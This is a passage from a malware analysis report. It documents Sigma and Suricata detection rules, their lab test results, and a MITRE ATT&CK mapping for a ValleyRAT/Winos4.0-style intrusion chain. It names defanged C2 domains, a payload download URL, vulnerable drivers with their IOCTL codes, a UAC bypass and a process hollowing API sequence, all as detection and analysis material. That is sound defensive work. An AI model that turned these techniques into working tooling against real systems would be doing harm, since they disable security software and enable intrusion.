*Figure 10: Screenshot of the YARA test results log showing three matches against target samples and zero false positives across 46,162 clean Windows files.*

### Sigma (`detections/sigma_01..06_*.yml`)
- `sigma_01_process_chain.yml`: CMSTPLUA -> `C:\Users\Public\`, `SysWOW64\rundll32.exe` `_MicrosoftEdgeUpdateCore@16`, and `cmd.exe /c "...\Temp\~*.Bat"`.
- `sigma_02_byovd_driver_load.yml`: Kernel driver loads (`Sysmon EID 6`) matching `RCFlCtrl.sys`/`ardrv.sys` SHA-256/Imphash or drivers loaded from `\AppData\Local\Temp\` without a `.sys` extension (closing a gap in earlier rules that missed extensionless numeric filenames).
- `sigma_03_byovd_service_install.yml`: Kernel driver service installation (`System EID 7045`) named `RCFlCtrl`/`ardrv` or referencing a non-`.sys` `ImagePath` under `%TEMP%`/`C:\Users\Public\`.
- `sigma_04_file_staging.yml`: Creation of `.Qt5Xml` files in `%TEMP%` and staging under `C:\Users\Public\@@@*` (`Sysmon EID 11`).
- `sigma_05_dns_c2.yml`: DNS queries to `shjwnq[.]cc` and `sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com` (`Sysmon EID 22`).
- `sigma_06_dll_sideload.yml`: Loading of unsigned `encrashrep.dll` or matching its SHA-256 hash (`Sysmon EID 7`).
- **Test results (`detections/sigma_test_results.txt`):** All 6 rules passed YAML syntax validation and were executed directly via `chainsaw 2.16.4` against all 5 Run-3 EVTX files (28.3 MiB), yielding **17 exact detections** and 0 false positives on the lab logs (not yet tested against clean production telemetry). They were further re-validated against Run-4 EVTX (**14 detections**) and Run-5 EVTX (**15 detections**) to verify resilience against randomized Stage-2 executable names (`CFDictionary.GetBoolean.exe`).

![Figure 11: Sigma test results log per rule](figures/fig11_hasil_sigma.png)

*Figure 11: Screenshot of the Sigma test results log against Run-3 EVTX files, broken down by rule.*

![Figure 12: Events matched by the Sigma rules](figures/fig12_event_sigma.png)

*Figure 12: Screenshot of the 17 matched events. Columns show UTC time, Event ID, RecordID, and rule name (truncated). Timestamps here represent event-logging time, which for Sysmon can lag slightly behind the event occurrence time cited in the narrative.*

### Suricata (`detections/suricata_case1_winos4.rules`)
- `sid:2026122701` (rev 2): DNS query for `shjwnq[.]cc`.
- `sid:2026122702` (rev 3, `HUNTING`): 16-byte binary handshake `|10 00 00 00|` on ports `[80,443]` with `stream_size:client,=,17` (1 SYN byte + 16 payload bytes) and fixed protocol byte `|00|` at offset 13 (derived from analysis of `0x10002280`).
- `sid:2026122703` (rev 2): TLS SNI `sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com`.
- `sid:2026122704` (rev 1): DNS query for `sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com`.
- **Test results (`detections/suricata_test_results.txt`):** All 4 rules were validated directly on the **Suricata 7.0.10 RELEASE** engine (`suricata -T`: 4 rules loaded successfully, 0 failed) against the Run-3 PCAP (`packets_20261218_100033.pcap`, 11,766 packets), producing **418 exact alerts** (`sid:2026122701`: 138 DNS; `sid:2026122702`: 275 = 138 original handshakes + 137 local FakeNet NAT duplicates; `sid:2026122703`: 4 TLS SNI; `sid:2026122704`: 1 DNS) with **0 false positives** across all 518 HTTP sessions and 156 TLS sessions.

  Live engine validation also uncovered and fixed a silent bug in draft `rev:2` (where `app-layer-protocol:!http` and `stream_size:client,=,16` previously yielded 0 alerts in Suricata 7.0 due to `ALPROTO_UNKNOWN` state on the initial packet and the 1-byte SYN sequence count).

![Figure 13: Suricata test results log](figures/fig13_hasil_suricata.png)

*Figure 13: Screenshot of the Suricata 7.0.10 test results log against the Run-3 PCAP. Domains are defanged for display.*

---

## MITRE ATT&CK

The following mapping has been validated against **MITRE ATT&CK Enterprise v20.2**. Three framework changes were applied: (1) sub-technique `T1574.002` (*DLL Side-Loading*) was deprecated and merged into `T1574.001` (*Hijack Execution Flow: DLL*) as of ATT&CK v17, (2) ATT&CK v19 split legacy *Defense Evasion* into `TA0005` (*Stealth*) and `TA0112` (*Defense Impairment*), and (3) `T1562.001` was deprecated and replaced by `T1685` (*Disable or Modify Tools*). Techniques `T1056.001` and `T1113` from earlier notes were removed because the referenced code belongs to the MFC library.

| Tactic (ATT&CK v20.2) | Technique ID | Technique Name | Status | Brief Evidence |
|---|---|---|---|---|
| Initial Access | `T1566.003` | Phishing: Spearphishing via Service | Reported | `.img` file reportedly received via WhatsApp (no chat artifact preserved) |
| Execution | `T1204.002` | User Execution: Malicious File | Observed | Execution of `E:\JJHWG6500Z.exe` from the mounted `.img` virtual drive |
| Execution | `T1059.003` | Command and Scripting Interpreter: Windows Command Shell | Observed | `cmd.exe /c` executing `rundll32` and 4 `%TEMP%\~*.Bat` files |
| Stealth / Execution | `T1574.001` | Hijack Execution Flow: DLL | Observed | Legitimate `EvernoteTray.exe` side-loading unsigned `EnCRaSHreP.dll` |
| Persistence / Priv Esc | `T1543.003` | Create or Modify System Process: Windows Service | Observed | Kernel driver services `RCFlCtrl` (Run-3/4/5) and `ardrv` (Run-5), both *demand start* |
| Privilege Escalation | `T1548.002` | Abuse Elevation Control Mechanism: Bypass User Account Control | Observed (CMSTPLUA) / Static (`ms-settings`) | `DllHost.exe` `{3E5FC7F9-...}` -> High Integrity Stage-2; static `ComputerDefaults.exe` fallback |
| Privilege Escalation | `T1068` | Exploitation for Privilege Escalation | Observed (both) | Dual-driver Ring-0 BYOVD: `RCFlCtrl.sys` (IOCTL `0x85000158`, Run-3/4/5) and `ardrv.sys` (IOCTL `0x00222000`, Run-5) |
| Defense Impairment (`TA0112`) | `T1685` | Disable or Modify Tools | Observed | Forced termination of `SecurityHealthSystray.exe` (1x) and `SecurityHealthService.exe` (4x) via `RCFlCtrl.sys`, plus two decoy processes named after Avast components (`aswEngSrv.exe`, `AFWSERV.exe`) via `ardrv.sys` |
| Stealth / Discovery | `T1497.003` | Virtualization/Sandbox Evasion: Time Based Checks | Observed | Hard date kill-switch `@2026-12-21#` (from `msedge_200_percent` config) checked via `GetLocalTime` |
| Stealth (`TA0005`) | `T1218.011` | System Binary Proxy Execution: Rundll32 | Observed | `SysWOW64\rundll32.exe` invoking `_MicrosoftEdgeUpdateCore@16` (bidirectional mutual watchdog verified in Run-4/5) |
| Stealth (`TA0005`) | `T1027` | Obfuscated Files or Information | Observed | VMProtect, RC4-encrypted `.rdata` strings & `msedge_200_percent` config (`0x100215f0`), encrypted `QT5*` driver resources |
| Stealth (`TA0005`) | `T1564.001` | Hide Artifacts: Hidden Files and Directories | Observed | `C:\Users\Public\@@@...` directory (*Hidden+ReadOnly*) and extensionless driver in `%TEMP%` (*Hidden*) |
| Stealth (`TA0005`) | `T1036.005` | Masquerading: Match Legitimate Resource Name or Location | Observed | `_MicrosoftEdgeUpdateCore@16` export, decoy Copilot symbols, and randomized Stage-2 filenames resembling system binaries |
| Defense Impairment / Persistence | `T1112` | Modify Registry | Static | `0x1001fdc0` & `0x1001f8e0` capable of writing `HKCU\Console\0` and `HKLM\SOFTWARE` -> `IpDates_i4` post-C2 |
| Stealth / Priv Esc | `T1055.012` | Process Injection: Process Hollowing | Static | `0x100207e0` & `0x10020490`: `CreateProcessA(CREATE_SUSPENDED)` + `VirtualAllocEx(RWX)` + `WriteProcessMemory` + `SetThreadContext` |
| Discovery | `T1057` | Process Discovery | Observed | Enumeration of `avpmapp.exe`, `sophosHealth.exe`, `bdservicehost.exe` (Frida trace) |
| Command and Control | `T1095` | Non-Application Layer Protocol | Observed (attempted) | 138 16-byte binary frames in PCAP to `shjwnq[.]cc` on TCP/80 & TCP/443 (sinkholed) |
| Command and Control | `T1105` | Ingress Tool Transfer | Observed (attempted) | `URLDownloadToFileW` request to `sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com/hdsnjksdn.bat` (sinkholed) |

---

## References

1. Acronis Threat Research Unit (Oleg Ishanov), *"WA Extractor and WA Sync: Inside a large-scale WhatsApp account-theft operation in APAC"*, December 17, 2026 — https://www.acronis.com/en/tru/posts/wa-extractor-and-wa-sync-inside-a-large-scale-whatsapp-account-theft-operation/
2. LOLDrivers Project, *"RCFlCtrl.sys (RedCastle Control Driver, UUID a7d2a088-b00b-4f5c-96ca-7a98070dddd5)"* — https://www.loldrivers.io/drivers/a7d2a088-b00b-4f5c-96ca-7a98070dddd5/
3. LOLDrivers Project, *"ardrv.sys (OPSWAT AppRemover Driver, UUID 9eb0156e-4c43-487f-be8c-40a7b19a4279, CVE-2026-36425)"* — https://www.loldrivers.io/drivers/9eb0156e-4c43-487f-be8c-40a7b19a4279/
4. Microsoft Learn, *"Microsoft Recommended Driver Block Rules"* (`DriverPolicy_Enforced.xml`, Policy `VersionEx 10.0.29545.0`) — https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/design/microsoft-recommended-driver-block-rules
5. MITRE ATT&CK Enterprise v20.2, technique pages and v17–v20 release notes (consolidation of `T1574.002` into `T1574.001`, split of `TA0005` and `TA0112`, replacement of `T1562.001` with `T1685`) — https://attack.mitre.org/resources/versions/
6. Microsoft Security Response Center, *CVE-2022-41091 / KB5019959: Windows Mark of the Web Security Feature Bypass Vulnerability (ISO/IMG propagation)* — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2022-41091
7. Zscaler ThreatLabz, *"Technical Analysis of the Latest Variant of ValleyRAT"*, June 10, 2024 — https://www.zscaler.com/blogs/security-research/technical-analysis-latest-variant-valleyrat
8. eSentire Threat Response Unit, *"Winos4.0 'Online Module' Staging Component Used in CleverSoar Campaign"*, December 18, 2024 — https://www.esentire.com/blog/winos4-0-online-module-staging-component-used-in-cleversoar-campaign
9. Proofpoint, *"TA4922: The Suspected Chinese Crime Group is Going Global"*, June 3, 2026 (`A1`, `S2`, `p3` key variants) — https://www.proofpoint.com/us/blog/threat-insight/ta4922-suspected-chinese-crime-group-going-global
10. Check Point Research, *"Cracking ValleyRAT: From Builder Secrets to Kernel Rootkits"*, December 10, 2025 — https://research.checkpoint.com/2025/cracking-valleyrat-from-builder-secrets-to-kernel-rootkits/
11. Security Affairs (Pierluigi Paganini), July 31, 2026, coverage of Cato CTRL's research on ValleyRAT in Japan (secondary source for `FaCai2024` and `IpDates_sun`) — https://securityaffairs.com/196347/apt/silverfox-targets-japanese-manufacturer-with-advanced-valleyrat-campaign.html

